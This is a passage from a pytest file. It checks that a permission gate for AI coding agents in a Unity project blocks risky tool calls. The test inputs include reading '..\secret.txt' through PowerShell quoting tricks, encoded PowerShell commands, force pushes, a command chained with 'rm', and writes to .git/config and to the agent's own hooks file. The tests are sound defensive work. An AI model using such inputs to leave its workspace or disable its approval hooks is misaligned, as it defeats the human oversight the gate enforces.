    (_CODEX_PS + "'cat inside.txt,..\\secret.txt'", "shell_inline_code"),
    (_CODEX_PS + "'ls Assets,\\\\host\\share'", "shell_inline_code"),
    (_CODEX_PS + "'cat \N{LEFT SINGLE QUOTATION MARK}..\\secret.txt"
                 "\N{RIGHT SINGLE QUOTATION MARK}'", "shell_inline_code"),
    (_CODEX_PS + "'cat \N{LEFT SINGLE QUOTATION MARK}\N{LATIN SMALL LETTER E WITH ACUTE}.txt"
                 "\N{RIGHT SINGLE QUOTATION MARK}'", "shell_inline_code"),
    # A shell outside the system locations may be a workspace binary.
    pytest.param(".\\tools\\sh.exe -c 'ls'", "shell_inline_code",
                 marks=pytest.mark.skipif(os.name != "nt", reason="a POSIX shell reads the backslashes as escapes")),
    ("C:\\Users\\x\\evil\\pwsh.exe -Command 'ls'", "shell_inline_code"),
    ("/tmp/bash -lc 'dotnet build'", "shell_inline_code"),
    ('"C:\\Program Files\\PowerShell\\powershell.exe" -Command \'dotnet build\'',
     "shell_inline_code"),
    # PowerShell strips these quotes, so the read leaves the workspace.
    (_CODEX_PS + "\"cat '..\\secret.txt'\"", "shell_inline_code"),
    ("/bin/bash -lc 'cat {..,x}/secret'", "shell_outside_workspace"),
])
async def test_codex_balanced_wrapped_risky_command_asks(balanced, ws, command, reason):
    decision, ev = await _codex_drive(_codex(ws), "item/commandExecution/requestApproval",
                                      {"command": command, "cwd": ws})
    assert decision == "decline"
    assert ev is not None and ev["risk_reason"] == reason


async def test_codex_side_session_declines_before_balanced(balanced, ws):
    s = _codex(ws, read_only=True)
    assert await _codex_drive(s, "item/commandExecution/requestApproval",
                              {"command": "npm test"}) == ("decline", None)


async def test_codex_structured_question_continues_in_balanced(balanced):
    from providers.codex_session import CodexSession

    s = CodexSession(6)
    s._send = AsyncMock()
    await s._handle_server_request({"id": 1, "method": "item/tool/requestUserInput",
                                    "params": {}})
    value = s._send.await_args.args[0]["result"]["value"]
    assert value.startswith("Proceed")


# ── agy hook (agy_step_gate.decide) ──────────────────────────────────────────

LAUNCHER = "C:\\Gamachine\\unityai.cmd"


@pytest.fixture
def agy_ws(ws, tmp_path_factory, monkeypatch):
    import agy_step_gate as gate
    monkeypatch.setattr(gate.agy_native_approval, "request_native_write",
                        lambda *args, **kwargs: (False, "native approval denied"))

    agents = os.path.join(ws, ".agents")
    os.makedirs(agents)
    with open(os.path.join(agents, "hooks.json"), "w", encoding="utf-8") as f:
        json.dump({gate.STEP_GATE_KEY: {"PreToolUse": []}}, f)
    state_dir = tmp_path_factory.mktemp("state")
    return ws, str(state_dir / "step-gate.json")


def _decide(state, mode, payload, cwd):
    import agy_step_gate as gate

    gate.write_state(state, mode, LAUNCHER, workspace=cwd)
    # agy names its workspace in every hook payload (measured, agy 1.5.15).
    raw = json.dumps({"toolCall": payload, "workspacePaths": [cwd]}).encode()
    return gate.decide(raw, state, windows=True, cwd=cwd)


def _run(command, cwd=None):
    args = {"CommandLine": command}
    if cwd:
        args["Cwd"] = cwd
    return {"name": "run_command", "args": args}


def _write(path):
    return {"name": "write_to_file", "args": {"TargetFile": path, "CodeContent": "x"}}


def test_agy_balanced_allows_routine_calls(agy_ws):
    ws, state = agy_ws
    for payload in (_run("npm test", ws), _run("git status"), _run("dotnet build -c Release", ws),
                    _run("whoami"), _write(os.path.join(ws, "Assets", "A.cs"))):
        assert _decide(state, "balanced", payload, ws)["decision"] == "allow", payload


CRITICAL_AGY_CALLS = [
    _run("Remove-Item Assets/A.cs"),
    _run("ri Assets/A.cs"),
    _run("npm install x"),
    _run("git push --force"),
    _run("powershell -EncodedCommand ZQA="),
    _run("npm test; rm x"),
    _write(".git/config"),
    _write("ProjectSettings/ProjectSettings.asset"),
    _write(".agents/hooks.json"),
    _write("../outside.cs"),
    {"name": "send_command_input", "args": {"Input": "y"}},
    {"name": "notebook_edit", "args": {}},
    {"name": "write_to_file", "args": {}},
]


@pytest.mark.parametrize("payload", CRITICAL_AGY_CALLS)
def test_agy_balanced_denies_critical_calls_and_points_to_the_bridge(agy_ws, payload):
    ws, state = agy_ws
    out = _decide(state, "balanced", payload, ws)
    assert out["decision"] == "deny"
    if out["reason"].startswith("Refused"):
        # The fixed Unity file rule: a relative path now resolves against the
        # agy workspace (a Unity project here), so it sees ProjectSettings.
        assert payload["name"] == "write_to_file"
    elif payload["name"] == "write_to_file":
        assert "native approval" in out["reason"]
    else:
        assert "unityai" in out["reason"]


def test_agy_balanced_critical_write_obeys_native_approval(agy_ws, monkeypatch):
    import agy_step_gate as gate
    from unittest.mock import Mock
    ws, state = agy_ws
    payload = _write(".agents/hooks.json")
    for approved in (True, False):
        ask = Mock(return_value=(approved, "native approval denied"))
        monkeypatch.setattr(gate.agy_native_approval, "request_native_write", ask)
        out = _decide(state, "balanced", payload, ws)
        assert out["decision"] == ("allow" if approved else "deny")
        ask.assert_called_once_with("write_to_file", payload["args"], ws, base=ws)


def test_agy_balanced_routine_write_does_not_ask(agy_ws, monkeypatch):
    import agy_step_gate as gate
    from unittest.mock import Mock
    ws, state = agy_ws
    ask = Mock(side_effect=AssertionError("routine write must not ask"))
    monkeypatch.setattr(gate.agy_native_approval, "request_native_write", ask)
    assert _decide(state, "balanced", _write(os.path.join(ws, "Assets", "A.cs")), ws)["decision"] == "allow"
    ask.assert_not_called()


@pytest.mark.parametrize("payload", CRITICAL_AGY_CALLS)
def test_agy_a_step_state_an_older_backend_left_denies_every_critical_call(agy_ws, payload):
    ws, state = agy_ws
    assert _decide(state, "step", payload, ws)["decision"] == "deny"


def test_agy_balanced_still_allows_the_bridge_call_shapes(agy_ws):
    ws, state = agy_ws
    bridge = _run(f'& "{LAUNCHER}" bash --command "git status"')
    assert _decide(state, "balanced", bridge, ws)["decision"] == "allow"


def test_agy_balanced_without_its_hooks_file_denies_without_approval(ws, tmp_path_factory, monkeypatch):
    import agy_step_gate as gate
    from unittest.mock import Mock
    ask = Mock(return_value=(False, "native approval denied"))
    monkeypatch.setattr(gate.agy_native_approval, "request_native_write", ask)
    state = str(tmp_path_factory.mktemp("s") / "step-gate.json")
    assert _decide(state, "balanced", _run("npm test", ws), ws)["decision"] == "deny"
    assert _decide(state, "balanced", _write(os.path.join(ws, "Assets", "A.cs")), ws)["decision"] == "deny"
    ask.assert_not_called()


def test_agy_balanced_applies_the_unity_file_rule_first(agy_ws):
    ws, state = agy_ws
    out = _decide(state, "balanced", _write(os.path.join(ws, "Assets", "A.cs.meta")), ws)
    assert out["decision"] == "deny" and ".meta" in out["reason"]


def test_agy_cwd_outside_the_workspace_is_critical(agy_ws, tmp_path_factory):
    ws, state = agy_ws
    elsewhere = str(tmp_path_factory.mktemp("elsewhere"))
    assert _decide(state, "balanced", _run("npm test", elsewhere), ws)["decision"] == "deny"
